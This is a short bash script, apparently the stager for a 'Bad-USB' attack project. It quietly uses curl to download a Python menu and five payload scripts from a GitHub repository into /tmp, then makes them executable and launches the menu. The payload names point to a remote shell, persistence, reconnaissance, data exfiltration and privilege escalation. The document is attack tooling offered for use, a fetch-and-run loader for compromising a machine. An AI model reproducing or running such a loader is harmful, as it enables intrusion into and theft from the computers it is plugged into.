#!/bin/bash
# Downloads the menu and all payload scripts from GitHub, then runs the menu.

echo "[*] Downloading menu.py..."
curl -sL https://raw.githubusercontent.com/YOUR_USERNAME/Bad-USB/main/menu.py -o /tmp/menu.py

echo "[*] Creating payloads directory..."
mkdir -p /tmp/payloads

echo "[*] Downloading payloads..."
curl -sL https://raw.githubusercontent.com/YOUR_USERNAME/Bad-USB/main/payloads/atk_shell.sh -o /tmp/payloads/atk_shell.sh
curl -sL https://raw.githubusercontent.com/YOUR_USERNAME/Bad-USB/main/payloads/atk_persist_heavy.sh -o /tmp/payloads/atk_persist_heavy.sh
curl -sL https://raw.githubusercontent.com/YOUR_USERNAME/Bad-USB/main/payloads/atk_recon_heavy.sh -o /tmp/payloads/atk_recon_heavy.sh
curl -sL https://raw.githubusercontent.com/YOUR_USERNAME/Bad-USB/main/payloads/atk_exfil_heavy.sh -o /tmp/payloads/atk_exfil_heavy.sh
curl -sL https://raw.githubusercontent.com/YOUR_USERNAME/Bad-USB/main/payloads/atk_privesc_heavy.sh -o /tmp/payloads/atk_privesc_heavy.sh

echo "[*] Setting execution permissions..."
chmod +x /tmp/payloads/*.sh

echo "[*] Starting the menu..."
python3 /tmp/menu.py